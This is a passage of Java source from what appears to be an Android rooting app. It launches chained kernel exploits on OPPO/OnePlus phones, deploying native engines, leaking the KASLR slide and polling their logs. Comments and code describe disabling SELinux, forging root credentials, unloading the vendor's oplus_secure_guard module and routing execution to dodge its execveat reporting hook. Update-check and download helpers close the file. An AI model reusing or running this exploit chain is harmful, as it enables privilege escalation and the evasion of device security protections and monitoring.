                    "pkill -f '/data/local/tmp/x99235/ek99235-spin' || true"}, baseEnv, "/");
        }
        return last;
    }

    /**
     * 6.18.21 实验链：先用 99491 引擎的 anchor-only 阶段泄漏 KASLR slide，
     * 再把 slide 交给 99235 引擎完成 8 字节 static_call 写和管理器 late-load。
     * 每个 6.18.21 build 使用各自编译的 99235 引擎和 guard_cleanup.ko。
     */
    private String runCve99235(String[] baseEnv, Option opt) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        File src = new File(nativeDir, opt.lib);
        if (!src.isFile()) throw new Exception("缺少 " + opt.lib);
        String work = "/data/local/tmp/cve99235";
        String logPath = work + "/99235.log";

        /* 引擎的 resolve_ksud() 只对 SukiSU (com.sukisu.ultra) 调 pm path；
         * 选中其它管理器（如 me.weishu.kernelsu）会 "pm path failed"。
         * 直接用 CVE99235_KSUD 指定管理器的 ksud 库，绕过 pm path。 */
        String ksudMgr = "";
        try {
            String libDir = getPackageManager()
                    .getApplicationInfo(managerPkg, 0).nativeLibraryDir;
            for (String n : new String[]{"libksud.so", "librgslxhhgys.so"}) {
                File f = new File(libDir, n);
                if (f.isFile()) { ksudMgr = f.getAbsolutePath(); break; }
            }
        } catch (Throwable ignored) {}

        List<String> preps = new ArrayList<String>();
        preps.add("mkdir -p " + work);
        preps.add("cp '" + src.getAbsolutePath() + "' " + work + "/cve99235");
        preps.add("chmod 755 " + work + "/cve99235");
        if (!ksudMgr.isEmpty()) {
            preps.add("cp '" + ksudMgr + "' " + work + "/ksud-mgr");
            preps.add("chmod 755 " + work + "/ksud-mgr");
        }
        for (String pc : preps) {
            String out = "";
            for (int attempt = 0; attempt < 3; attempt++) {
                if (attempt > 0) Thread.sleep(500);
                out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc}, baseEnv, "/");
                if (!out.contains("Command cancelled by user")) break;
            }
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("99235 部署失败: " + out.trim());
        }

        String slide = null;
        try {
            List<String> leakEnv = new ArrayList<String>();
            leakEnv.add("PATH=/system/bin:/system/xbin:/data/adb/ksu/bin");
            leakEnv.add("HOME=/");
            leakEnv.add("CVE99491_ANCHOR_ONLY=1");
            leakEnv.add("CVE99491_WORKDIR=/data/local/tmp/cve99491");
            if (opt.payload != null && opt.payload.length() > 0) {
                File prof = new File(getExternalFilesDir(null), opt.payload);
                copyAsset(opt.payload, prof);
                String prep = "mkdir -p /data/local/tmp/cve99491 && cp '"
                        + prof.getAbsolutePath()
                        + "' /data/local/tmp/cve99491/profile.json && "
                        + "chmod 644 /data/local/tmp/cve99491/profile.json";
                String po = Shz.exec(new String[]{"/system/bin/sh", "-c", prep},
                        baseEnv, "/");
                if (po.contains("__ERR__") || !po.contains("__EXIT__0"))
                    append("[!] 部署 99491 profile 失败: " + po.trim());
                else {
                    leakEnv.add("CVE99491_PROFILE=/data/local/tmp/cve99491/profile.json");
                    append("[*] 已部署 99491 profile: " + opt.payload);
                }
            }
            String leakLib = (opt.arg != null && opt.arg.length() > 0)
                    ? opt.arg : "libk61821r.so";
            String leakCmd = "cd /data/local/tmp && timeout 180 '"
                    + nativeDir + "/" + leakLib + "' --mode=real_cred";
            String leakOut = Shz.exec(new String[]{"/system/bin/sh", "-c", leakCmd},
                    leakEnv.toArray(new String[0]), "/");
            append(leakOut);
            Matcher m = Pattern.compile("(?i)(?:kaslr\\s+)?slide=(0x[0-9a-f]+)").matcher(leakOut);
            while (m.find()) slide = m.group(1);
        } catch (Throwable t) {
            append("[!] 99491 slide 泄漏阶段异常: " + t);
        }
        if (slide != null) append("[*] 99491 slide=" + slide);
        else append("[!] 99491 未产出 slide，回退 99235 自带 KASLR leak");

        List<String> env = new ArrayList<String>();
        env.add("PATH=/system/bin:/system/xbin:/data/adb/ksu/bin");
        env.add("HOME=/");
        env.add("CVE99235_MANAGER_PKG=" + managerPkg);
        env.add("CVE99235_KMI=android17-6.18");
        env.add("CVE99235_TIMING=1");
        if (!ksudMgr.isEmpty()) env.add("CVE99235_KSUD=" + work + "/ksud-mgr");
        StringBuilder run = new StringBuilder();
        /* 99491 阶段在 tracefs 里留下的开关/大缓冲会让 99235 的整段 trace
         * 读完变慢；启动前复位 tracing_on、清空 trace、把缓冲缩回默认值。 */
        run.append("echo 0 > /sys/kernel/tracing/tracing_on 2>/dev/null; ")
           .append("echo > /sys/kernel/tracing/trace 2>/dev/null; ")
           .append("echo 1409 > /sys/kernel/tracing/buffer_size_kb 2>/dev/null; ");
        run.append("cd ").append(work).append(" && ");
        run.append("setsid '").append(work).append("/cve99235' --all");
        if (slide != null) run.append(" ").append(slide);
        run.append(" </dev/null > ").append(logPath)
                .append(" 2>&1 & sleep 1; echo CVE99235_STARTED");
        String launch = Shz.exec(new String[]{"/system/bin/sh", "-c", run.toString()},
                env.toArray(new String[0]), "/");
        append("[*] 启动 99235: " + launch.trim());
        if (!launch.contains("CVE99235_STARTED"))
            throw new Exception("99235 启动失败: " + launch.trim());

        String last = "";
        for (int i = 0; i < 330; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 200 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty()) last = tail;
            if (tail.contains("all-in-one done")
                    || tail.contains("kernelsu_live=true")
                    || tail.contains("LATE_LOAD_RC=exit status: 0")
                    || tail.contains("parking")
                    || tail.contains("FAILED")
                    || tail.contains("REFUSE")
                    || tail.contains("SLIDE LEAK FAILED")) break;
        }
        if (last.contains("parking") || last.contains("FAILED") || last.contains("REFUSE")) {
            Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "pkill -f '/data/local/tmp/cve99235/cve99235' || true"}, baseEnv, "/");
        }
        return last;
    }

    /**
     * 内核是否带 oplus_secure_guard 的 execveat 上报钩子：模块在（MTK 版名字是
     * oplus_secure_guard，高通是 _new），或 tracefs 暴露了 android_vh_secureguard_*
     * tracepoint；只有 BL 未解锁（verifiedbootstate != orange）时钩子才生效。
     */
    private boolean hasSecureguardExecHook(String[] env) {
        try {
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "G=''; "
                            + "{ ls /sys/module 2>/dev/null; "
                            + "if [ -r /proc/modules ]; then cut -d' ' -f1 /proc/modules; fi; } "
                            + "| grep -qx 'oplus_secure_guard' && echo SG_OLD; "
                            + "{ ls /sys/module 2>/dev/null; "
                            + "if [ -r /proc/modules ]; then cut -d' ' -f1 /proc/modules; fi; } "
                            + "| grep -qx 'oplus_secure_guard_new' && echo SG_NEW; "
                            + "{ cat /sys/kernel/tracing/available_events 2>/dev/null "
                            + "|| cat /sys/kernel/debug/tracing/available_events 2>/dev/null; } "
                            + "| grep -q secureguard && echo SG_TP; "
                            + "grep -qwE 'oplus_exec_hook|oplus_report_execveat' /proc/kallsyms 2>/dev/null "
                            + "&& echo SG_SYM; "
                            + "getprop ro.boot.verifiedbootstate; true"}, env, "/");
            /* guard 模块（oplus_secure_guard / _new）在 6.1 MTK 和 6.12.69 高通
             * 上都存在，但只有 MTK 版那套 execveat 钩子需要把引擎挪到
             * /data/local/tmp（它只豁免该前缀）。6.12.69 的
             * oplus_secure_guard_new 是 kprobe 型（kallsyms 里无 exec_hook
             * 符号、旧名模块不在），交给引擎自己 rmmod / wipe kprobe，
             * 不动执行路径。 */
            boolean guardOld = out.contains("SG_OLD");
            boolean guardNew = out.contains("SG_NEW");
            boolean guard = guardOld || guardNew;
            boolean execHook = out.contains("SG_TP") || out.contains("SG_SYM") || guardOld;
            boolean locked = !out.toLowerCase().contains("orange");
            append("[*] oplus_secure_guard: old=" + guardOld + " new=" + guardNew
                    + ", MTK execveat 钩子=" + execHook
                    + ", locked=" + locked
                    + (execHook && locked ? " → 引擎走 /data/local/tmp"
                            : (guard ? " → guard 交给引擎 rmmod/kprobe wipe" : "")));
            return execHook && locked;
        } catch (Throwable t) {
            append("[!] secureguard 检测失败，按无钩子处理: " + t);
            return false;
        }
    }

    /* CVE-2026-98260 · capfirst（plf110-root-research 的流程）：
     * 引擎 = prebuilt/timer_capfirst3，参数 capfirst，从 /data/local/tmp 运行。
     * 顺序：slide 校准（零写 cap_ambient，uid 不变）→ 关 SELinux 并回读
     * enforce==0 → 清 panic_on_warn → 写 child cap_effective 拿
     * CAP_SYS_MODULE（uid 仍 2000）→ child 自己 rmmod oplus_secure_guard →
     * 最后零写 uid/gid → child setresgid/setuid(0) 并 exec 一次性验证 shell
     * （id + attr/current + echo ROOT_SHELL_OK）。成功标志是 ROOT_SHELL_OK。 */
    /* CVE-2026-97935 · tracefs 命名 hist 触发器 UAF（juzi-spin）。
     * 引擎放 /data/local/tmp/juzi-spin，profile 由 assets 写 /data/local/tmp/juzi.profile；
     * 6.1 这条路在 creds 阶段之后走 ksud late-load（EK_KSKUD/EK_KMI/EK_PKG），
     * 不装 kernelsu .ko。输出重定向到 /data/local/tmp/juzi-stage.log。 */
    private String runJuzi97935(String[] baseEnv, Option opt) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        String work = "/data/local/tmp";
        String logPath = "/data/local/tmp/juzi-stage.log";
        /* 上一轮的 juzi-spin 在 verify 之后 for(;;) pause() 常驻，直接 cp 到同名文件
         * 会 "Text file busy"。先杀掉残留、再拷到临时文件 mv 过去。
         * 注意用 pidof（按进程名精确匹配 juzi-spin），不能用 ps|grep：那条 sh 命令行
         * 自己就带 "juzi-spin" 字样，grep 会匹配到自己，kill -9 把自己干掉（beta15
         * 日志里 "juzi-spin 已部署: 137" 就是这么来的，cp 根本没执行）。 */
        String co = Shz.exec(new String[]{"/system/bin/sh", "-c",
                "for p in $(pidof juzi-spin 2>/dev/null); do kill -9 $p 2>/dev/null; done; "
                        + "sleep 0.2; "
                        + "rm -f " + work + "/juzi-spin.new; "
                        + "cp '" + nativeDir + "/libjuzi97935.so' " + work + "/juzi-spin.new"
                        + " && chmod 755 " + work + "/juzi-spin.new"
                        + " && mv -f " + work + "/juzi-spin.new " + work + "/juzi-spin"
                        + " && wc -c " + work + "/juzi-spin"},
                baseEnv, "/");
        append("[*] juzi-spin 已部署: " + co.replace("__EXIT__", "").trim());
        File dir = new File(getExternalFilesDir(null), "juzi");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        File pf = copyAsset(opt.arg, new File(dir, "juzi.profile"));
        String pfOut = Shz.exec(new String[]{"/system/bin/sh", "-c",
                "cp '" + pf.getAbsolutePath() + "' " + work + "/juzi.profile"
                        + " && chmod 644 " + work + "/juzi.profile && wc -c " + work + "/juzi.profile"},
                baseEnv, "/");
        append("[*] 97935 profile 已部署: " + pfOut.replace("__EXIT__", "").trim());
        String ksud = "";
        try {
            ksud = getPackageManager().getApplicationInfo(managerPkg, 0).nativeLibraryDir
                    + "/libksud.so";
        } catch (Throwable ignored) {}
        if (!ksud.isEmpty()) {
            Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + ksud + "' /data/local/tmp/ksud && chmod 755 /data/local/tmp/ksud"},
                    baseEnv, "/");
        }
        String cmd = "rm -f " + logPath + "; cd " + work
                + " && EK_SCHEME=cve-2026-97935 EK_PROFILE=" + work + "/juzi.profile"
                + " EK_KMI=android14-6.1 EK_PKG=" + managerPkg
                + " EK_KSKUD=/data/local/tmp/ksud EK_UID0=1"
                + " setsid ./juzi-spin run </dev/null > " + logPath
                + " 2>&1 & sleep 1; echo JUZI_STARTED";
        String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
        StringBuilder sb = new StringBuilder(out);
        for (int i = 0; i < 150; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 200 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            boolean done = tail.contains("ksu: done uid=")
                    || tail.contains("97935: prep failed")
                    || tail.contains("LEAK_FAIL")
                    || tail.contains("B_REG_FAIL")
                    || tail.contains("97935: ") && tail.contains("failed")
                    || tail.contains("BINDING INCOMPLETE")
                    || tail.contains("PROFILE RELEASE MISMATCH")
                    || tail.contains("ksu: load FAILED")
                    || tail.contains("ksu: guard unload FAILED")
                    || tail.contains("module unresolved 15s");
            if (done) {
                sb.append(tail);
                return sb.toString();
            }
            if (i > 0 && i % 15 == 0) {
                append("[*] 97935 仍在执行，已等待 " + (i * 2) + " 秒…");
            }
            if (i == 149) sb.append(tail);
        }
        return sb.toString();
    }

    private String runTimerCapfirst(String[] baseEnv, Option opt) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        String logPath = "/data/local/tmp/timer98260.log";
        String work = "/data/local/tmp";
        /* 旧的 libtimer98260cf.so（单段 capfirst，含我们改的 fake-cred 尾段）已经
         * 不再使用：6.1 系列改走文档的 timer_capfirst3 + timer_ksu2 两段式，
         * 两份二进制 + oplus98260_stage.sh 在下面部署。 */
        /* 6.1 系列收尾按《OplusRoot-98260-KernelSU》文档一一对应：两段式
         *   timer_capfirst3 capfirst → 关 SELinux / 卸 guard / 一次性 uid=0
         *   timer_ksu2 fake           → fake cred (full caps) + ksud late-load
         * 由 oplus98260_stage.sh 编排（阶段日志各写自己的文件，只有 /proc/modules
         * 里出现 kernelsu/sukisu/sevenk 才把 KSU_LOADED + ROOT_SHELL_OK 打到
         * timer98260.log —— App 只认这一行）。 */
        for (String[] pair : new String[][]{
                {"libtimer_capfirst3.so", "timer_capfirst3"},
                {"libtimer_ksu2.so", "timer_ksu2"}}) {
            String src2 = nativeDir + "/" + pair[0];
            String dst2 = work + "/" + pair[1];
            String co2 = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + src2 + "' " + dst2 + " 2>/dev/null"
                            + " || { mv " + dst2 + " " + dst2 + ".old 2>/dev/null;"
                            + " cp '" + src2 + "' " + dst2 + "; };"
                            + " chmod 755 " + dst2 + " && ls -l " + dst2}, baseEnv, "/");
            append("[*] " + pair[1] + " 已部署: " + co2.replace("__EXIT__", "").trim());
            if (!co2.contains(pair[1]))
                throw new Exception(pair[1] + " 部署失败: " + co2.trim());
        }
        try {
            File sdir = new File(getExternalFilesDir(null), "timer98260");
            if (!sdir.exists()) sdir.mkdirs();
            File sf = copyAsset("oplus98260_stage.sh",
                    new File(sdir, "oplus98260_stage.sh"));
            String scp = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + sf.getAbsolutePath() + "' " + work + "/oplus98260_stage.sh"
                            + " && chmod 755 " + work + "/oplus98260_stage.sh"
                            + " && ls -l " + work + "/oplus98260_stage.sh"}, baseEnv, "/");
            append("[*] oplus98260_stage.sh 已部署: " + scp.replace("__EXIT__", "").trim());
            if (!scp.contains("oplus98260_stage.sh"))
                throw new Exception("oplus98260_stage.sh 部署失败: " + scp.trim());
        } catch (Throwable t) {
            throw new Exception("oplus98260_stage.sh 部署失败: " + t);
        }
        /* KernelSU 的 ksud 叫 libksud.so；SukiSU Nova 把它打包成随机名
         * （比如 libyucppfwmak.so）。把管理器 nativeLibraryDir 里的 .so 逐个
         * 拷到 /data/local/tmp 试 --version，输出含 ksud/kernelsu/sukisu/apatch
         * 的就是 ksud，拷成 /data/local/tmp/ksud 并传 MGR_KSUD。 */
        String ksuEnv = "";
        try {
            String ndir = getPackageManager()
                    .getApplicationInfo(managerPkg, 0).nativeLibraryDir;
            String kprobe = "K=''; ND='" + ndir + "'; "
                    + "if [ -f \"$ND/libksud.so\" ]; then K=\"$ND/libksud.so\"; fi; "
                    + "if [ -z \"$K\" ]; then for f in \"$ND\"/*.so; do "
                    + "[ -f \"$f\" ] || continue; "
                    + "cp \"$f\" /data/local/tmp/.ksu_probe 2>/dev/null || continue; "
                    + "chmod 755 /data/local/tmp/.ksu_probe; "
                    + "if /data/local/tmp/.ksu_probe --version 2>&1 | grep -qiE 'ksud|kernelsu|sukisu|apatch'; "
                    + "then K=\"$f\"; break; fi; done; rm -f /data/local/tmp/.ksu_probe; fi; "
                    + "if [ -n \"$K\" ] && cp \"$K\" /data/local/tmp/ksud 2>/dev/null "
                    + "&& chmod 755 /data/local/tmp/ksud; then echo \"KSUD_FOUND=$K\"; "
                    + "else echo KSUD_MISSING; fi";
            String kout = Shz.exec(new String[]{"/system/bin/sh", "-c", kprobe}, baseEnv, "/");
            append("[*] 管理器 ksud 探测: " + kout.replace("__EXIT__", "").trim());
            if (kout.contains("KSUD_FOUND=")) ksuEnv = " MGR_KSUD=/data/local/tmp/ksud";
        } catch (Throwable t) {
            append("[!] 管理器 ksud 探测失败: " + t);
        }
        String kpEnv = kpTimerEnv(baseEnv);
        String cmd = "rm -f " + logPath + "; cd " + work
                + " && MGR_PKG=" + managerPkg + ksuEnv + kpEnv
                + " setsid /system/bin/sh -c '/system/bin/sh " + work + "/oplus98260_stage.sh;"
                + " echo ENGINE_RC=$?'"
                + " </dev/null > " + logPath
                + " 2>&1 & sleep 1; echo TIMER_STARTED";
        String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
        StringBuilder sb = new StringBuilder(out);
        for (int i = 0; i < 150; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 120 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            boolean done = tail.contains("ROOT_SHELL_OK")
                    || tail.contains("KSU_MISSING")
                    || tail.contains("helper missing")
                    || tail.contains("[+] done")
                    || tail.contains("parking without reap")
                    || tail.contains("kernel mismatch")
                    || tail.contains("cred leak failed")
                    || tail.contains("base calibration failed")
                    || tail.contains("no KASLR slide after calibration")
                    || tail.contains("slide calibration plant failed")
                    || tail.contains("selinux still enforcing after pre write")
                    || tail.contains("panic_on_warn not cleared")
                    || tail.contains("no CAP_SYS_MODULE-capable plant value")
                    || tail.contains("guard still present after CAP_SYS_MODULE plant")
                    || tail.contains("no successful uid plant")
                    || tail.contains("not supported")
                    || tail.contains("ENGINE_RC=")
                    || tail.contains("[sig] ");
            if (done) {
                sb.append(tail);
                return sb.toString();
            }
            if (i > 0 && i % 15 == 0) {
                append("[*] Timer capfirst 仍在执行，已等待 " + (i * 2) + " 秒…");
            }
            if (i == 149) sb.append(tail);
        }
        return sb.toString();
    }

    private String runTimer(String[] baseEnv) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        String logPath = "/data/local/tmp/timer98260.log";
        String mgrKsu = "";
        try {
            mgrKsu = getPackageManager()
                    .getApplicationInfo(managerPkg, 0).nativeLibraryDir
                    + "/libksud.so";
        } catch (Throwable ignored) {}
        String[] ksrc = { mgrKsu };
        for (String ks : ksrc) {
            if (ks.isEmpty()) continue;
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + ks + "' /data/local/tmp/ksud; chmod 755 "
                    + "/data/local/tmp/ksud 2>/dev/null"}, baseEnv, "/");
            if (out.contains("__EXIT__0")) break;
        }
        /* 6.6 分支（RMX3687 / Pad3 / PKB110 6.6.30）用单独编的 66 版库，
         * 与 6.18 分支的 libtimer98260.so 保持独立代码。 */
        String tlib = "libtimer98260.so";
        if (release.contains("g3b30dff93dd7")
                || release.contains("g80a775ace889")
                || release.contains("gc6f5283046c6")) {
            tlib = "libtimer98260_66.so";
        }
        /* MTK 版 oplus_secure_guard 带 execveat 上报钩子（arch/arm64/kernel/secureguard/
         * rootguard/oplus_exec_hook.c）：非 /data/local/tmp 的 /data 路径 exec，
         * uid!=0 → kevent 上报（userspace 的 exsystemservice 随即弹“安全警告”并在 15 秒后
         * PowerManager.reboot()），uid==0 → execve_block + EPERM。Timer 会用
         * execve("/proc/self/exe") 重造子进程，默认在 App 的 nativeLibraryDir
         * （/data/app/.../lib/arm64）里跑 → 正好命中，稳定弹窗+重启（Ace 5 竞速版）。
         * 检测到这种钩子（且 BL 未解锁）时改到 /data/local/tmp 跑：钩子对该前缀只做
         * root_check 不上报；ksud 也指到 /data/local/tmp/ksud（上面已从管理器拷好）。 */
        boolean sgHook = hasSecureguardExecHook(baseEnv);
        /* g5fd39602326e（6.12.69，OnePlus 15 / Turbo 7 Pro 系，含 Ace 6 至尊版
         * PMB110 17.0.1.200）：这台实测带 execveat 上报钩子，但
         * hasSecureguardExecHook() 的三个探测点在上面全读不到（/proc/kallsyms 对
         * shell 不可读 → preflight 的 kallsyms=no；tracefs 没有 secureguard 事件名；
         * 模块名是 oplus_secure_guard_new 不是老名）→ 判成“钩子=false”，引擎就在
         * /data/app nativeLibraryDir 里跑，run_plant 的 execve("/proc/self/exe")
         * 命中上报 → 弹“安全警告”+15 秒重启（日志里 98260 还没拿到 root 就弹了）。
         * 这一支固定按 6.1 的做法：一律拷到 /data/local/tmp 跑，并带
         * MGR_KSUD=/data/local/tmp/ksud（root 后 exec /data/app/.../libksud.so 会被
         * execve_block，管理器那份上面已经拷成 /data/local/tmp/ksud）。
         * 同一机型（一加 Ace6 至尊版 / OnePlus Ace6 Ultra = PMB110 / OP64D7L1）的
         * 其它版本一起覆盖：17.0.2.300 → 6.12.69 gb1d12d482d76（同 gb1d 日志里
         * 检测同样是“钩子=false”）、16.0.10.500 → 6.12.58 g7704a1ae279b，
         * 以及 Shark-en 表里列到的 6.12.69 g242e1a07f878。按机型判断就不会波及
         * 共用这几支内核的其他机型（OnePlus 15 / Ace7 等）。 */
        /* 所有 6.12 内核也固定走 /data/local/tmp（和 6.1 两段式一样）：
         * MTK secureguard 的 execveat 上报钩子在这几支 6.12 上探测不到
         * （/proc/kallsyms 不可读、tracefs 没事件名、模块名是
         * oplus_secure_guard_new），sgHook 恒为 false → 引擎在 /data/app
         * nativeLibraryDir 里 execve("/proc/self/exe") 命中上报 →
         * 弹“安全警告”+15 秒重启。钩子对 /data/local/tmp 前缀只做
         * root_check 不上报。 */
        boolean forceTmp = release.contains("g5fd39602326e")
                || Build.MODEL.contains("PMB110")
                || Build.MODEL.contains("OP64D7L1")
                || release.startsWith("6.12")
                /* PYS110：GhostKey 也是把 native 拷到 /data/local/tmp 再跑；
                 * MTK 的 execveat/secureguard 钩子只对 /data/local/tmp 豁免，而
                 * 我们的 plant 正是靠 execve("/proc/self/exe") 触发的。 */
                || release.contains("g9f3e0d04f8d6");
        String runDir = nativeDir;
        String runTlib = tlib;
        String sgEnv = "";
        if (sgHook || forceTmp) {
            String dst = "/data/local/tmp/" + tlib;
            String cpOut = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + nativeDir + "/" + tlib + "' " + dst
                            + " && chmod 755 " + dst + " && ls -l " + dst},
                    baseEnv, "/");
            append((sgHook ? "[*] 检测到 secureguard exec 钩子 → Timer 改到 /data/local/tmp 运行: "
                    : "[*] 固定走 /data/local/tmp（execveat 钩子检测不命中）: ")
                    + cpOut.replace("__EXIT__", "").trim());
            runDir = "/data/local/tmp";
            sgEnv = " MGR_KSUD=/data/local/tmp/ksud";
        }
        String kpEnv = kpTimerEnv(baseEnv);
        String cmd = "rm -f " + logPath + "; cd " + runDir
                + " && MGR_PKG=" + managerPkg + sgEnv + kpEnv
                + " setsid /system/bin/sh -c './" + runTlib + " fake; echo ENGINE_RC=$?'"
                + " </dev/null > " + logPath
                + " 2>&1 & sleep 1; echo TIMER_STARTED";
        String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
        StringBuilder sb = new StringBuilder(out);
        /* The chain sprays and retries plants; on slower devices it needs more
         * than the old 120s budget, and "plant finished" is not the same as
         * "module loaded". */
        for (int i = 0; i < 180; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 200 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            boolean done = tail.contains("KSU_LOADED")
                    || tail.contains("KSU_MISSING")
                    || tail.contains("ROOT_SHELL_OK")
                    || tail.contains("child report uid=")
                    || tail.contains("su works via")
                    || tail.contains("no working su")
                    || tail.contains("base calibration failed")
                    || tail.contains("cred leak failed")
                    || tail.contains("kernel mismatch")
                    || tail.contains("cred leak failed")
                    || tail.contains("child report missing")
                    || tail.contains("parking without reap")
                    || tail.contains("stage selinux failed")
                    || tail.contains("stage fake_cred failed")
                    || tail.contains("trigger never ready")
                    || tail.contains("exec tid not received")
                    || tail.contains("timer site slide not page aligned")
                    || tail.contains("victim not captured")
                    || tail.contains("bad base=")
                    || tail.contains("not supported")
                    || tail.contains("ENGINE_RC=")
                    || tail.contains("[sig] ");
            if (done) {
                sb.append(tail);
                return sb.toString();
            }
            if (i > 0 && i % 15 == 0) {
                append("[*] Timer 仍在执行，已等待 " + (i * 2) + " 秒…");
            }
            if (i == 179) sb.append(tail);
        }
        return sb.toString();
    }

    private long currentVersionCode() {
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            return pi.getLongVersionCode();
        } catch (Throwable t) {
            return 0;
        }
    }

    private String fetchText(String url) {
        return fetchText(url, 5000, 8000);
    }

    private String fetchText(String url, int connectMs, int readMs) {
        HttpURLConnection c = null;
        try {
            URL u = new URL(url + (url.contains("?") ? "&" : "?") + "t=" + System.currentTimeMillis());
            c = (HttpURLConnection) u.openConnection();
            c.setConnectTimeout(connectMs);
            c.setReadTimeout(readMs);
            c.setInstanceFollowRedirects(true);
            c.setRequestProperty("User-Agent", "OplusRoot-Update/1.0");
            c.setRequestProperty("Cache-Control", "no-cache");
            int code = c.getResponseCode();
            if (code < 200 || code >= 300) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append('\n');
            r.close();
            return sb.toString();
        } catch (Throwable t) {
            return null;
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private static String findFirst(String src, String regex) {
        if (src == null) return null;
        try {
            java.util.regex.Matcher m = java.util.regex.Pattern.compile(regex).matcher(src);
            return m.find() ? m.group(1) : null;
        } catch (Throwable t) {
            return null;
        }
    }

    private static String httpGetText(String url, String referer,
                                      int connectMs, int readMs) throws Exception {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(url).openConnection();
            c.setConnectTimeout(connectMs);
            c.setReadTimeout(readMs);
            c.setInstanceFollowRedirects(true);
            c.setRequestProperty("User-Agent", LANZOU_UA);
            c.setRequestProperty("Accept", "text/html,application/xhtml+xml,*/*");
            if (referer != null) c.setRequestProperty("Referer", referer);
            int code = c.getResponseCode();
            if (code < 200 || code >= 300) throw new java.io.IOException("HTTP " + code);
            java.io.InputStream in = c.getInputStream();
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            return new String(bo.toByteArray(), "UTF-8");
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private static String httpPostForm(String url, String body, String referer,
                                       int connectMs, int readMs) throws Exception {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(url).openConnection();
            c.setConnectTimeout(connectMs);
            c.setReadTimeout(readMs);
            c.setInstanceFollowRedirects(true);
            c.setDoOutput(true);
            c.setRequestMethod("POST");
            c.setRequestProperty("User-Agent", LANZOU_UA);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            if (referer != null) c.setRequestProperty("Referer", referer);
            c.setRequestProperty("X-Requested-With", "XMLHttpRequest");
            byte[] out = body.getBytes("UTF-8");
            c.setFixedLengthStreamingMode(out.length);
            java.io.OutputStream os = c.getOutputStream();
            os.write(out);
            os.close();
            int code = c.getResponseCode();
            if (code < 200 || code >= 300) throw new java.io.IOException("HTTP " + code);
            java.io.InputStream in = c.getInputStream();
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            return new String(bo.toByteArray(), "UTF-8");
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private static int[] parseVersionParts(String v) {
        int[] r = new int[]{0, 0, 0};
        if (v == null) return r;
        int dash = v.indexOf('-');
        String s = dash >= 0 ? v.substring(0, dash) : v;
        String[] p = s.split("\\.");
        for (int i = 0; i < 3 && i < p.length; i++) {
            String digits = p[i].replaceAll("[^0-9]", "");
            try { r[i] = Integer.parseInt(digits); } catch (Throwable ignored) {}
        }
        return r;
    }

    private static int compareVersionNames(String a, String b) {
        int[] x = parseVersionParts(a), y = parseVersionParts(b);
        for (int i = 0; i < 3; i++) {
            if (x[i] != y[i]) return x[i] < y[i] ? -1 : 1;
        }
        if (a == null) return b == null ? 0 : -1;
        if (b == null) return 1;
        return a.compareTo(b);
    }

    private static String parseJsVar(String html, String name) {
        return findFirst(html, "var\\s+" + java.util.regex.Pattern.quote(name)
                + "\\s*=\\s*'([^']*)'");
    }

    /* Lanzou randomises the names of the two JS variables that hold the
     * filemoreajax t/k nonce on every page load (e.g. ibfbhx/_hdnjq became
     * ibhgnp/_hfspi). Resolve them through the object literal that uses
     * them, with an inline-literal fallback. */
    private static String resolveLanzouParam(String html, String key) {
        String v = findFirst(html, "'" + key + "'\\s*:\\s*'([^']*)'");
        if (v != null) return v;
        String var = findFirst(html,
                "'" + key + "'\\s*:\\s*([A-Za-z_$][A-Za-z0-9_$]*)");
        if (var != null) return parseJsVar(html, var);
        return null;
    }

    private String fetchLanzouLatestName(String folder) throws Exception {
        folder = folder.trim();
        java.net.URL fu = new java.net.URL(folder);
        String host = fu.getProtocol() + "://" + fu.getHost()
                + (fu.getPort() > 0 ? ":" + fu.getPort() : "");
        String html = httpGetText(folder, null, 6000, 9000);
        String t = resolveLanzouParam(html, "t");
        String k = resolveLanzouParam(html, "k");
